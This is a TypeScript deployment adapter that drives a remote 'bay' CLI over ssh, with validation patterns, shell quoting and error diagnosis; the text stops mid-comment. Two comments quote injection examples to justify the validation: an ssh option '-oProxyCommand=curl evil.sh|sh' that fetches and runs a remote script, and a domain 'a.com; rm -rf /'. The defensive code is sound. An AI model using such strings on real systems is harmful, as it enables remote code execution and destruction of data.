import { randomBytes } from "node:crypto";

import { $inject, $store, AlephaError } from "alepha";
import { buildOptions, BuildSlices, PackageManagerUtils } from "alepha/cli";
import { BuildManifestReader } from "alepha/cli";
import { EnvUtils, type RunnerMethod } from "alepha/command";
import { $logger } from "alepha/logger";
import { FileSystemProvider, ShellProvider } from "alepha/system";

import { infraOptions } from "../atoms/infraOptions.ts";
import {
  type BayEnvironmentOptions,
  bayEnvironmentOptionsSchema,
} from "../schemas/bayEnvironmentOptions.ts";
import {
  BAY_OWNED_SECRET_KEYS,
  EXCLUDED_SECRET_KEYS,
  resolveSecretKeySet,
  selectSecrets,
} from "../secretKeys.ts";
import {
  InfraAdapter,
  type InfraContext,
  type InfraState,
  type SecretState,
} from "./InfraAdapter.ts";

/**
 * Deploys to Alepha Bay  -  a self-hosted application server on a machine you own.
 *
 * **There is no credential here, and that is the design.** This drives the
 * `bay` CLI on the host through the machine's own `ssh` binary, and `bay` is
 * itself a thin client of a unix socket whose permissions the kernel enforces.
 * So authorization is two facts that already exist on the host: the SSH key
 * gets you a shell as some user, and that user's membership in the control
 * group gets you the socket. Nothing is stored under `~/.config`, nothing is
 * refreshed, and nothing can leak into a CI log.
 *
 * This replaced an OAuth device-grant flow against a Bay admin panel  -  an HTTP
 * API that was never written. What it deploys is unchanged: `alepha build`
 * emits `dist/manifest.json`, `alepha pack` wraps it with `migrations/`, and
 * Bay reads the manifest to decide what to provision. A second description of
 * the same app is exactly the code↔infra drift the derived manifest prevents,
 * which is why `provision` stays empty.
 */
export class BayAdapter extends InfraAdapter<BayEnvironmentOptions> {
  protected readonly manifestReader = $inject(BuildManifestReader);
  static readonly id = "bay";
  static readonly options = bayEnvironmentOptionsSchema;

  protected readonly slices = $inject(BuildSlices);
  protected readonly log = $logger();
  protected readonly fs = $inject(FileSystemProvider);
  protected readonly shell = $inject(ShellProvider);
  protected readonly pm = $inject(PackageManagerUtils);
  protected readonly envUtils = $inject(EnvUtils);
  // The workspace's resolved build configuration, read for one question only:
  // whether this app is a static site. See `build` and `secrets`.
  protected readonly buildOptions = $store(buildOptions);
  // Read for `infra().secrets.keys` alone  -  the explicit allowlist override,
  // the same one `CloudflareAdapter` honours.
  protected readonly options = $store(infraOptions);

  /**
   * The unix group Bay publishes its control socket to.
   *
   * `defaultControlGroup` on the Go side. A host started with
   * `--control-group` uses another name, so every message that mentions this
   * says which group was looked for rather than asserting there is only one.
   */
  protected readonly controlGroup = "bay-control";

  /**
   * What an app name and an environment name are allowed to look like.
   *
   * Matches the keys Bay itself accepts. Anything else is refused before it
   * reaches a command line  -  see {@link assertSafe}.
   */
  protected readonly appKeyPattern = /^[a-z0-9][a-z0-9._-]*$/;

  /**
   * A plain hostname. Deliberately excludes `*`: Bay answers ACME over HTTP-01
   * and TLS-ALPN, neither of which can prove a wildcard, so passing one through
   * would fail on the host with a certificate error naming nothing about this
   * configuration.
   */
  protected readonly hostnamePattern =
    /^[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?)*$/;

  /**
   * An ssh destination: `host`, `user@host`, or an alias from `~/.ssh/config`.
   *
   * The leading character is the load-bearing part. A value starting with `-`
   * is consumed by ssh as an OPTION rather than a destination, so a "host" of
   * `-oProxyCommand=curl evil.sh|sh` would execute before any remote shell
   * exists. OpenSSH has no reliable `--` terminator, so this pattern is the
   * defence.
   */
  protected readonly destinationPattern =
    /^[A-Za-z0-9_][A-Za-z0-9._-]*(@[A-Za-z0-9][A-Za-z0-9.-]*)?$/;

  /**
   * An absolute filesystem path for `--control-socket`, excluding shell
   * metacharacters.
   *
   * Anchored at both ends like the other patterns here: the value is quoted
   * before it reaches `ssh` (see {@link quote}) too, but validating it up
   * front is what still catches a future caller that forgets to.
   */
  protected readonly socketPathPattern = /^\/[\w./-]+$/;

  /**
   * The Bay this environment deploys to.
   *
   * A Bay is a machine someone owns, so unlike Cloudflare there is no global
   * destination to assume  -  it has to be configured. Passed to `ssh` verbatim,
   * so it may be an alias from `~/.ssh/config`, which is where a port, an
   * identity file or a jump host belong. `$BAY_HOST` wins so CI needs no edit
   * to a committed config.
   */
  protected host(ctx: InfraContext<BayEnvironmentOptions>): string {
    const configured = process.env.BAY_HOST || ctx.options.host;
    if (!configured) {
      throw new AlephaError(
        `No Bay host for environment "${ctx.env}". Set it in alepha.config.ts  -  ` +
          `infra({ environments: { ${ctx.env}: bay({ host: "deploy@bay.example.com" }) } })  -  ` +
          "or export BAY_HOST.",
      );
    }
    this.assertSafe("host", configured, this.destinationPattern);
    return configured;
  }

  /**
   * The absolute path to Bay's control socket on the host, when this
   * environment needs to say so explicitly.
   *
   * Bay's default root is the *relative* path `./bay-data`, and an ssh
   * command runs non-interactively with cwd `$HOME`  -  so on any host whose
   * Bay root is not `$HOME/bay-data` (every `--root /var/lib/bay` install,
   * for one), Bay's own guess at the socket path misses and every command
   * this adapter sends fails to find it. `$BAY_SOCKET` on the Bay host is
   * Bay's own escape hatch for this, but it cannot be relied on here: a
   * non-interactive ssh command reads neither `~/.profile` nor, on
   * Debian/Ubuntu's default, `~/.bashrc`, so there is nowhere reliable to
   * export it from. Passing `--control-socket` on every command (see
   * {@link bayArgv}) sidesteps needing a remote shell profile at all.
   *
   * `$BAY_SOCKET` in this process's own environment overrides the config,
   * the same way `$BAY_HOST` overrides {@link host}. Undefined is the normal
   * case: with nothing configured, Bay's own default-root guess is left to
   * work or fail on its own.
   */
  protected socket(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const configured = process.env.BAY_SOCKET || ctx.options.socket;
    if (!configured) {
      return undefined;
    }
    this.assertSafe("control socket path", configured, this.socketPathPattern);
    return configured;
  }

  /**
   * What a stack name, and the environment of a stack, are allowed to look
   * like: `stackNamePattern` on the Go side. Narrower than
   * {@link appKeyPattern}: no dot, because a member app is named
   * `<stack>.<service>`.
   */
  protected readonly stackKeyPattern = /^[a-z0-9]([a-z0-9-]{0,40}[a-z0-9])?$/;

  /**
   * A compose service name, as Compose allows it. It comes back from the Bay
   * and goes onto a command line, so it is checked like everything else.
   */
  protected readonly servicePattern = /^[A-Za-z0-9][A-Za-z0-9_.-]*$/;

  /**
   * The Bay stack this environment deploys into, or undefined for an app
   * deployed on its own.
   *
   * `$BAY_STACK` overrides the config, the same way `$BAY_HOST` overrides
   * {@link host}. With a stack the environment is the stack environment's
   * name too, so it is held to the same pattern: Bay would refuse it
   * otherwise, after the pack.
   */
  protected stack(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const configured = process.env.BAY_STACK || ctx.options.stack;
    if (!configured) {
      return undefined;
    }
    this.assertSafe("stack", configured, this.stackKeyPattern);
    this.assertSafe("stack environment", ctx.env, this.stackKeyPattern);
    return configured;
  }

  /**
   * Every instance on the Bay, from `bay list`.
   *
   * Stack members are instances too, named `<stack>.<service>`, and carry
   * their stack, service, kind and, for an app service, the app it runs
   * (`stackApp`, its `x-lore.app`).
   */
  protected async listInstances(
    ctx: InfraContext<BayEnvironmentOptions>,
    host: string,
  ): Promise<BayInstance[]> {
    let answer: string;
    try {
      answer = await this.remote(ctx, this.bayArgv(ctx, ["list"]));
    } catch (error) {
      throw this.explain(host, error);
    }
    let parsed: unknown;
    try {
      parsed = JSON.parse(answer.trim() || "[]");
    } catch {
      // Anything but JSON means something other than `bay list` answered  -
      // the same reasoning `deployedUrl` uses for `bay deploy`. Without this,
      // `alepha infra status` against a login banner or a shell error dies on a
      // parse error naming neither Bay nor the host.
      throw new AlephaError(
        `Bay at ${host} answered \`bay list\` with something other than JSON: ${answer.slice(0, 300)}`,
      );
    }
    // `bay list` marshals a nil slice as `null`, not `[]`, on a Bay with
    // nothing deployed. Calling .filter on that throws with a message naming
    // neither Bay nor the empty host.
    return (parsed as BayInstance[] | null) ?? [];
  }

  /**
   * The service of `<stack>/<env>` that runs this app: the one whose
   * `x-lore: { app }` names it.
   *
   * Asked of the Bay rather than read from a local `compose.yml`: the file
   * applied on the host is the truth, and a stack deployed from Lore has no
   * copy in the app's repository. So the stack environment has to exist,
   * which is also what Bay needs before it accepts an artifact for it.
   */
  protected async stackService(
    ctx: InfraContext<BayEnvironmentOptions>,
    stack: string,
    host: string,
  ): Promise<string> {
    const target = `${stack}/${ctx.env}`;
    const services = (await this.listInstances(ctx, host)).filter(
      (instance) =>
        instance.stack === stack &&
        instance.env === ctx.env &&
        instance.serviceKind === "app",
    );
    const mine = services.filter(
      (instance) => instance.stackApp === ctx.project,
    );
    if (mine.length === 1 && mine[0].service) {
      this.assertSafe("service", mine[0].service, this.servicePattern);
      return mine[0].service;
    }
    if (mine.length > 1) {
      throw new AlephaError(
        `Stack ${target} on ${host} has ${mine.length} services running ${ctx.project} ` +
          `(${mine.map((instance) => instance.service).join(", ")}): one app is one service. ` +
          "Give each its own x-lore.app in compose.yml.",
      );
    }
    if (services.length === 0) {
      throw new AlephaError(
        `Stack ${target} on ${host} has no app service. Deploy the stack first ` +
          `(bay stack deploy ${target} compose.yml, or lore stack deploy), ` +
          `with a service carrying x-lore: { app: ${ctx.project} }.`,
      );
    }
    const named = services
      .map((instance) =>
        instance.stackApp
          ? `${instance.service} (${instance.stackApp})`
          : instance.service,
      )
      .join(", ");
    throw new AlephaError(
      `No service of stack ${target} on ${host} runs ${ctx.project}; its app services are ${named}. ` +
        `Set x-lore: { app: ${ctx.project} } on one of them and redeploy the stack. ` +
        "A service listed without its app is from a Bay older than the stackApp field: upgrade it, then redeploy the stack.",
    );
  }

  /**
   * Refuses a value that has no business on a command line.
   *
   * `ssh` joins its command arguments into ONE string and hands it to the
   * remote login shell, so the local argv-array form protects nothing on the
   * far side: a domain of `a.com; rm -rf /` would run as two commands. Values
   * are quoted as well (see {@link quote})  -  this is the half that still works
   * the day someone adds a field and forgets to quote it.
   *
   * The message names the value and the rule, because "invalid input" sends
   * the reader to the wrong file.
   */
  protected assertSafe(label: string, value: string, pattern: RegExp): void {
    if (!pattern.test(value)) {
      throw new AlephaError(
        `Refusing to put ${label} "${value}" on an ssh command line: it does not match ${pattern}. ` +
          "ssh hands its arguments to the remote login shell as a single string, so a value " +
          "carrying shell metacharacters would run as a command.",
      );
    }
  }

  /**
   * Makes one argument literal for the remote shell.
   *
   * The same rule `NodeShellProvider.buildShellCommand` uses: a plainly safe
   * token is left alone so logs and test assertions stay readable, and
   * everything else is single-quoted  -  nothing expands inside single quotes,
   * so `;`, backticks, `$(…)` and `|` cannot break out.
   */
  protected quote(value: string): string {
    if (/^[\w./:=@%,+-]+$/.test(value)) {
      return value;
    }
    return `'${value.replaceAll("'", `'\\''`)}'`;
  }

  /**
   * Runs one command on the Bay and returns what it printed.
   *
   * `BatchMode=yes` is not optional: without it a deploy in CI sits at a
   * passphrase prompt forever, and a hung prompt is indistinguishable from a
   * hung deploy. Everything else about the connection  -  port, identity, jump
   * host, multiplexing  -  is `~/.ssh/config`'s business, which is the whole
   * reason this shells out to `ssh` instead of speaking the protocol.
   */
  protected async remote(
    ctx: InfraContext<BayEnvironmentOptions>,
    argv: string[],
    options: { stdin?: Uint8Array } = {},
  ): Promise<string> {
    return await this.shell.run(
      [
        "ssh",
        "-o",
        "BatchMode=yes",
        this.host(ctx),
        argv.map((arg) => this.quote(arg)).join(" "),
      ],
      { capture: true, stdin: options.stdin },
    );
  }

  /**
   * Builds the argv for one `bay` subcommand, appending `--control-socket
   * <path>` when one is configured for this environment.
   *
   * Every `bay` subcommand accepts the flag, so every caller that runs one
   * goes through this. `id -nG`, used by {@link login} to check group
   * membership before ever asking `bay` anything, is NOT a Bay command and
   * must never be built with this  -  the flag would be meaningless to it.
   */
  protected bayArgv(
    ctx: InfraContext<BayEnvironmentOptions>,
    args: string[],
  ): string[] {
    const socket = this.socket(ctx);
    return socket
      ? ["bay", ...args, "--control-socket", socket]
      : ["bay", ...args];
  }

  /**
   * The hostnames this environment asks Bay to serve, canonical first.
   *
   * Repeatable AND comma-separated on Bay's side, because both shapes turn up:
   * a hand-typed apex plus `www`, and a value pasted out of a config file. One
   * `--domain` per host is the form that cannot be misparsed.
   *
   * Empty is the normal case: with no domain Bay composes
   * `<name>[-<env>].<baseDomain>` itself, so a workspace that configures
   * nothing still lands somewhere predictable.
   */
  protected domains(ctx: InfraContext<BayEnvironmentOptions>): string[] {
    const configured = ctx.options.domain;
    if (!configured) {
      return [];
    }
    return configured
      .split(",")
      .map((host) => host.trim())
      .filter(Boolean)
      .map((host) => {
        this.assertSafe("domain", host, this.hostnamePattern);
        return host;
      });
  }

  /**
   * Turns whatever `ssh` failed with into a sentence naming the fix.
   *
   * Each branch fails at a different layer and wants a different fix, and
   * several share vocabulary that would misfire if the branches were
   * reordered  -  each one's comment says which lower branch it would
   * otherwise fall into, and each is a bad diagnosis for that other cause:
   *
   * - "no control socket found" means Bay never even tried to dial anything
   *    -  nothing was passed via `--control-socket` and its own relative-path
   *   guess found no file. That is NOT a group problem, so it must not
   *   produce the `usermod` advice below it.
   * - A permission-denied dial naming a `.sock` path IS the group problem:
   *   the socket file was found (its directory is world-readable) but this
   *   user was refused. The expensive one, because the key works and the
   *   shell opens before it surfaces.
   * - A refused `--secrets-file` is a `bay` older than that flag. Ordered
   *   first because it is the most specific string here and the cheapest to
   *   act on; it also carries the one reassurance none of the others can, that
   *   the deploy failed before anything moved.
   * - A `bay` that answers with its usage banner does not know the subcommand
   *   it was given, which on a host that has not been upgraded is what a
   *   secrets push gets. Ordered first because it is the one branch keyed on
   *   text nothing else produces; checked against the real banner, it matches
   *   none of the patterns below, so unlike its neighbours it is not sitting
   *   there to win a race.
   * - `bay` treating `-` as a literal filename means it predates stdin
   *   support and needs upgrading  -  not that it is missing from PATH.
   * - A dial that fails with "no such file or directory" (rather than
   *   "permission denied") means the configured `socket` path itself is
   *   wrong  -  the file it names does not exist  -  which is a config fix, not
   *   a PATH problem or a group problem.
   */
  protected explain(host: string, error: unknown): AlephaError {
    const detail = String(
      (error as { stderr?: string })?.stderr ||
        (error as Error)?.message ||
        error,
    ).trim();

    if (/Alepha application server/i.test(detail)) {
      // `bay` prints its whole usage banner and exits 2 for a subcommand it
      // does not know, which is what a host that predates `bay env` says to
      // the `bay env list` of `inspect`. Without this branch it falls through
      // to the generic "ssh to HOST failed", which hands the reader a page of
      // usage text and no statement of what is wrong or what to do about it.
      return new AlephaError(
        `Signed in to ${host}, but its \`bay\` does not know the command it was sent: ` +
          "it answered with its usage banner instead. Upgrade `bay` on the " +
          `host (see https://github.com/alepha-dev/alepha/blob/main/bay/INSTALL.md). (${detail.slice(0, 200)})`,
      );
    }
    if (/unknown flag "--secrets-file"/i.test(detail)) {
      // `checkFlags` refuses a flag it does not know, which is what a `bay`
      // from before `--secrets-file` says to a deploy carrying secrets. The
      // good news is in the second sentence: this fires while the artifact is
      // still on stdin, so nothing has been unpacked and the previous release
      // is still serving.
      return new AlephaError(
        `Signed in to ${host}, but its \`bay\` does not know \`--secrets-file\`, so this app's ` +
          "secrets have nowhere to go. Upgrade `bay` on the host (see https://github.com/alepha-dev/alepha/blob/main/bay/INSTALL.md). " +
          "Nothing was deployed  -  the release that was serving still is. " +
          `(${detail.slice(0, 200)})`,
      );
    }
    if (/unknown flag "--backup-policy"/i.test(detail)) {
      // The same refusal as above, from a `bay` that predates per-app backup
      // policies. Refused while the artifact was still on stdin.
      return new AlephaError(
        `Signed in to ${host}, but its \`bay\` does not know \`--backup-policy\`, so this ` +
          "environment's `backup` option has nowhere to go. Upgrade `bay` on the host (see " +
          "https://github.com/alepha-dev/alepha/blob/main/bay/INSTALL.md), or remove `backup` " +
          "for now. Nothing was deployed  -  the release that was serving still is. " +
          `(${detail.slice(0, 200)})`,
      );
    }
    if (/backup policy declared by the app/i.test(detail)) {
      // Bay applies an app's policy within bounds the host keeps (keep at
      // most 365 per rule, never everything forever, no lifecycle pruning)
      // and checks it before staging the upload.
      return new AlephaError(
        `${host} refused this environment's \`backup\` option: ${detail.slice(0, 300)}. ` +
          "Fix it in alepha.config.ts. Nothing was deployed  -  the release that was serving still is.",
      );
    }
    if (/no control socket found/i.test(detail)) {
      return new AlephaError(
        `Signed in to ${host}, but Bay never found its own control socket  -  nothing was passed via ` +
          "--control-socket, and its own default guess (a relative path resolved under $HOME) " +
          `missed. Set \`socket\` for this environment in alepha.config.ts to the socket's actual ` +
          `path on the host. (${detail})`,
      );
    }
    if (/permission denied/i.test(detail) && /\.sock/i.test(detail)) {
      // Must stay ahead of the bare "permission denied" branch below, which
      // this text also matches and would misdiagnose as a refused SSH key.
      return new AlephaError(
        `Signed in to ${host}, but Bay's control socket refused that user  -  it is not in the ` +
          `"${this.controlGroup}" group. On the host: usermod -aG ${this.controlGroup} <user>, ` +
          `then open a new session. (${detail})`,
      );
    }
    if (/open -:/i.test(detail)) {
      // `os.Open("-")` failing is what a `bay` from before "-" meant stdin
      // looks like. Contains "no such file or directory", so it must stay
      // ahead of the generic PATH branch below, which would otherwise claim
      // `bay` isn't installed when it plainly is.
      return new AlephaError(
        `Signed in to ${host}, but its \`bay\` is too old to read the deploy artifact from stdin  -  ` +
          `it tried to open a file literally named "-". Upgrade \`bay\` on the host. (${detail})`,
      );
    }
    if (
      /dial unix/i.test(detail) &&
      /no such file or directory/i.test(detail)
    ) {
      // Also contains "no such file or directory", so it too must stay ahead
      // of the generic PATH branch below.
      return new AlephaError(
        `Signed in to ${host}, but nothing is listening at the configured control socket path. ` +
          `Check the \`socket\` value for this environment in alepha.config.ts. (${detail})`,
      );
    }
    if (/permission denied|publickey/i.test(detail)) {
      return new AlephaError(
        `${host} refused the SSH key. Add your public key to ~/.ssh/authorized_keys on the host, ` +
          `or point \`host\` at a ~/.ssh/config entry that uses the right one. (${detail})`,
      );
    }
    if (
      /command not found|no such file or directory|\bnot found\b/i.test(detail)
    ) {
      // The third alternative is for `dash`, whose login shell says
      // "bay: not found" rather than "command not found".
      return new AlephaError(
        `Signed in to ${host}, but \`bay\` is not on that user's PATH. Install it, or add its ` +
          `directory to the login shell's PATH  -  an ssh command runs a non-interactive shell, ` +
          `which reads a different profile. (${detail})`,
      );
    }
    return new AlephaError(`ssh to ${host} failed: ${detail}`);
  }

  /**
   * Checks the Bay answers before anything expensive happens.
   *
   * Probes with `bay list`, not `bay version`: on the Go side `version` is
   * `fmt.Println(version)`  -  a local constant, printed without ever dialing
   * the control socket. It proves only that ssh works and `bay` is on PATH,
   * so every wrong `socket` path, every missing group membership, and `bay
   * serve` being down would all survive it and only surface after a full
   * build and pack  -  exactly the two minutes this method's own reason for
   * existing is to save. `list` is the cheapest command that actually reaches
   * the socket, and {@link inspect} already parses its answer.
   *
   * Runs first in `up` precisely so a bad host costs a second rather than a
   * two-minute build.
   */
  async authenticate(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    await run({
      name: `check ${host}`,
      handler: async () => {
        try {
          await this.remote(ctx, this.bayArgv(ctx, ["list"]));
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(`Reached ${host}  -  Bay's control socket answered.`);
      },
    });
  }

  /**
   * Reports whether the SSH key and the group membership are both in place.
   *
   * There is nothing to log into  -  this adapter stores no credential. The
   * group is checked FIRST, via `id -nG`: a direct, portable answer that does
   * not depend on the exact wording a denied dial happens to produce on this
   * OS, and it skips an ssh round trip to the control socket that would only
   * fail predictably anyway. Only once that passes does this touch the
   * socket at all  -  with `bay list`, the same probe {@link authenticate}
   * uses  -  so the closing message is actually earned rather than inferred
   * from `id -nG` alone.
   */
  async login(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    await run({
      name: `check ${host}`,
      handler: async () => {
        let groups: string;
        try {
          groups = await this.remote(ctx, ["id", "-nG"]);
        } catch (error) {
          throw this.explain(host, error);
        }
        if (!groups.trim().split(/\s+/).includes(this.controlGroup)) {
          throw new AlephaError(
            `Reached ${host}, but that user is not in the "${this.controlGroup}" group, so Bay's ` +
              `control socket is unreachable. On the host: usermod -aG ${this.controlGroup} <user>, ` +
              "then open a new session. (A Bay started with --control-group uses a different name.)",
          );
        }

        try {
          await this.remote(ctx, this.bayArgv(ctx, ["list"]));
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(
          `Reached ${host}, and that user's membership in "${this.controlGroup}" reaches Bay's ` +
            "control socket  -  deploys will be accepted.",
        );
      },
    });
  }

  /**
   * Refuses, honestly.
   *
   * Doing nothing quietly would be worse: the user would believe access had
   * been revoked. SSH keys are not Alepha's to revoke, so this says where they
   * actually live.
   */
  async logout(
    ctx: InfraContext<BayEnvironmentOptions>,
    _run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    throw new AlephaError(
      `Nothing to log out of  -  this adapter stores no credential. Access to ${host} is your SSH ` +
        "key: remove the public key from ~/.ssh/authorized_keys on the host to revoke it, or drop " +
        `the user from the "${this.controlGroup}" group to stop deploys without closing the account.`,
    );
  }

  /**
   * Composes an `alepha` CLI invocation for whatever package manager the
   * project actually uses.
   *
   * `yarn` was hardcoded, so deploying an npm, pnpm or bun workspace failed at
   * the build step with the package manager's own error  -  for one downstream
   * app, a yarn complaint about a lockfile that does not exist because the
   * project has a `package-lock.json`. Nothing in the message mentioned Bay,
   * the adapter, or yarn being an assumption.
   *
   * Each manager has its own way to run a binary out of `node_modules/.bin`,
   * and only yarn takes it bare. `npm run alepha` was the first attempt at this
   * and is wrong for a different reason: `run` looks for a package.json SCRIPT
   * named `alepha`, which an app has no reason to declare.
   */
  protected async cli(
    ctx: InfraContext<BayEnvironmentOptions>,
    args: string,
  ): Promise<string> {
    const pm = await this.pm.getPackageManager(ctx.root);
    switch (pm) {
      case "yarn":
        return `yarn alepha ${args}`;
      case "pnpm":
        return `pnpm exec alepha ${args}`;
      case "bun":
        return `bunx alepha ${args}`;
      default:
        return `npx alepha ${args}`;
    }
  }

  /**
   * Builds the artifact Bay consumes.
   *
   * `--runtime node` and nothing else. A workerd bundle is resolved against
   * Cloudflare's export conditions and has no node-runnable entry point, so Bay
   * refuses it at deploy time: better to never produce one.
   */
  async build(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    if (ctx.prebuilt) {
      // Nothing target-specific to regenerate: there is no wrangler.jsonc
      // equivalent, because everything Bay needs is already in the manifest.
      return;
    }
    /*
      `node` is forced rather than inherited, and that is deliberate: a
      workerd slice is resolved against Cloudflare's export conditions and
      leaves no entry point node can run, so a workspace configured for
      Cloudflare would otherwise deploy to Bay, fail to boot, and report only
      "never became ready".

      `static` is the one declaration that must survive, because it is not a
      different way of building a server: it is the absence of one. Forcing a
      node slice over it built a server bundle for a site that has no process,
      shipped it, and left Bay to spawn it.

      ⚠️ It is now a RUNTIME rather than a target, and it narrows rather than
      replaces: a workspace declaring `["node", "workerd"]` would pack both
      slices, and Bay would take the node one correctly, but the workerd half is
      megabytes Bay never runs. Naming one keeps the artifact the size of
      what it is for.
    */
    const runtime = this.runtime(ctx);

    await run({
      name: "build (bay)",
      handler: async () => {
        await this.shell.run(
          await this.cli(ctx, `build --runtime=${runtime}`),
          { root: ctx.root },
        );
      },
    });
  }

  /**
   * The one slice this environment ships: `static` for a static site, else
   * the server runtime `bay({ runtime })` names, `node` by default.
   */
  protected runtime(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): "node" | "bun" | "static" {
    if (this.slices.isStaticBuild(this.buildOptions)) {
      return "static";
    }
    return ctx.options?.runtime === "bun" ? "bun" : "node";
  }

  /**
   * Bay packs an existing node, bun or static artifact and never bundles
   * here. The slice must be the one this environment ships.
   */
  protected async validateDeployArtifact(ctx: InfraContext): Promise<void> {
    const wanted = this.runtime(ctx as InfraContext<BayEnvironmentOptions>);
    try {
      const dist = this.fs.join(ctx.root, "dist");
      const manifest = await this.manifestReader.read(
        this.fs.join(dist, "manifest.json"),
      );
      const slice = manifest.runtimes.find(
        (entry) =>
          entry.runtime === wanted ||
          (wanted !== "static" && entry.runtime === "static"),
      );
      if (
        !slice ||
        (slice.runtime !== "static" &&
          (!slice.entry ||
            !(await this.fs.exists(this.fs.join(dist, slice.entry))))) ||
        (slice.runtime === "static" &&
          !(await this.fs.exists(this.fs.join(dist, "public"))))
      ) {
        throw new AlephaError(
          `Missing supported ${wanted === "bun" ? "bun" : "node"}/static artifact.`,
        );
      }
    } catch (error) {
      throw new AlephaError(
        `Cannot deploy the local Bay artifact: ${error instanceof Error ? error.message : String(error)} Build it with alepha build --runtime ${wanted === "bun" ? "bun" : "node"} (or static), or run alepha deploy for the full pipeline.`,
      );
    }
  }

  /**
   * The slice to name with `bay deploy --runtime`, when Bay would not take it
   * on its own: Bay runs the first node or bun slice in declared order, so a
   * universal `dist/` (node, workerd, bun) deployed to a `bay({ runtime:
   * "bun" })` environment has to say `bun`. Undefined when the declared order
   * already lands on it, which keeps the deploy valid on a Bay that predates
   * the flag.
   */
  protected async sliceToName(
    ctx: InfraContext,
  ): Promise<"node" | "bun" | undefined> {
    const wanted = this.runtime(ctx as InfraContext<BayEnvironmentOptions>);
    if (wanted === "static") {
      return undefined;
    }
    const path = this.fs.join(ctx.root, "dist", "manifest.json");
    if (!(await this.fs.exists(path))) {
      return undefined;
    }
    const manifest = await this.manifestReader.read(path);
    const first = manifest.runtimes.find(
      (entry) => entry.runtime === "node" || entry.runtime === "bun",
    );
    return first && first.runtime !== wanted ? wanted : undefined;
  }

  /**
   * Packs the artifact and pipes it into `bay deploy -` in one ssh invocation.
   *
   * With a `stack`, into `bay deploy <stack>/<env>/<service> -` instead: only
   * the app's service of that stack environment is redeployed.
   *
   * Piped rather than staged: `scp` to a temp path would double the artifact on
   * the host's disk, leave litter behind when a deploy dies mid-way, and cost
   * three round trips instead of one.
   */
  async deploy(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<string | undefined> {
    const host = this.host(ctx);
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    // Validated before `pack` runs: two minutes of work must not precede a
    // rejection that was knowable from the config alone. `socket`'s result
    // is discarded here  -  it exists purely to validate early; `bayArgv`
    // below re-derives it once there is something to deploy.
    const stack = this.stack(ctx);
    const domains = this.domains(ctx);
    this.socket(ctx);
    const backupPolicy = this.backupPolicy(ctx);

    await this.validateDeployArtifact(ctx);
    const slice = await this.sliceToName(ctx);

    // In a stack, the target is the service that runs this app, asked of the
    // Bay before the pack for the same reason: a stack that is not there, or
    // names no service for this app, is knowable without building anything.
    let target: string | undefined;
    if (stack) {
      target = `${stack}/${ctx.env}/${await this.stackService(ctx, stack, host)}`;
      if (domains.length > 0) {
        // Not passed: a stack service is routed by its stack, and a domain
        // set on the member would be replaced by the next stack deploy.
        this.log.info(
          `Not passing domain ${domains.join(", ")}: ${target} is routed by its stack ` +
            "(x-lore.routes, or bay stack route on the host).",
        );
      }
    }

    let artifact = "";
    await run({
      name: "pack",
      handler: async () => {
        // `--name` rather than letting `pack` derive it: left alone it names
        // the artifact after `package.json`, which `infra({ name })` is
        // free to differ from. `pack` then reported success and the deploy
        // failed on a file it never wrote. Passing the name makes the two
        // sides one input instead of two derivations. Safe to interpolate:
        // `assertSafe` cleared `ctx.project` above, and `pack` re-validates.
        await this.shell.run(
          await this.cli(ctx, `pack --name ${ctx.project}`),
          { root: ctx.root },
        );
        artifact = this.fs.join(ctx.root, `${ctx.project}-latest.tar.zst`);
        if (!(await this.fs.exists(artifact))) {
          throw new AlephaError(`\`alepha pack\` produced no ${artifact}.`);
        }
      },
    });

    // The app's own secrets ride along with the artifact  -  see `secrets()` for
    // why this is not a second command. A static site is skipped: it has no
    // process and no `.env`, and Bay refuses a secrets file for one outright.
    const secretsPath = this.slices.isStaticBuild(this.buildOptions)
      ? undefined
      : await this.stageSecrets(ctx, run);

    let url: string | undefined;
    await run({
      name: `deploy → ${host}`,
      handler: async () => {
        // `bay deploy <stack>/<env>/<service> -` redeploys that one service
        // of the stack environment, blue/green, against its current revision.
        const args = target
          ? ["deploy", target, "-"]
          : ["deploy", "-", "--name", ctx.project, "--env", ctx.env];
        if (!target) {
          for (const domain of domains) {
            args.push("--domain", domain);
          }
        }
        if (secretsPath) {
          args.push("--secrets-file", secretsPath);
        }
        if (backupPolicy) {
          args.push("--backup-policy", backupPolicy);
        }
        if (slice) {
          args.push("--runtime", slice);
        }

        let answer: string;
        try {
          // `new Uint8Array(...)` copies the buffer `readFile` already holds,
          // so peak memory here is roughly twice the artifact's size. Fine at
          // the ~10 MB an Alepha bundle plus migrations typically is; this
          // does not stream, so a much larger artifact would want a
          // different path.
          answer = await this.remote(ctx, this.bayArgv(ctx, args), {
            stdin: new Uint8Array(await this.fs.readFile(artifact)),
          });
        } catch (error) {
          // Bay consumes a file it can read as secrets, on success and on a
          // refused key. One survives a deploy that never reached Bay (ssh
          // refused, `bay` missing, the control socket down) or a file Bay
          // refused unread, which it leaves where it is. Swept here rather than
          // left, because that file is plaintext credentials.
          //
          // Best-effort and silent: whatever went wrong above is the error the
          // caller needs, and a failed cleanup must not replace it with a
          // complaint about `rm`.
          if (secretsPath) {
            await this.sweepSecrets(ctx, secretsPath);
          }
          throw this.explain(host, error);
        }
        url = this.deployedUrl(answer);
        const source = this.appSecretSource(answer);
        if (source) {
          this.log.info(`APP_SECRET: ${source}`);
        }
        const warning = this.restoreWarning(answer);
        if (warning) {
          this.log.warn(warning);
        }
      },
    });
    return url;
  }

  /**
   * The environment's `backup` option as the JSON `--backup-policy` takes,
   * or `undefined` when there is none to send.
   *
   * Inline rather than staged like the secrets: it is no secret, and `quote`
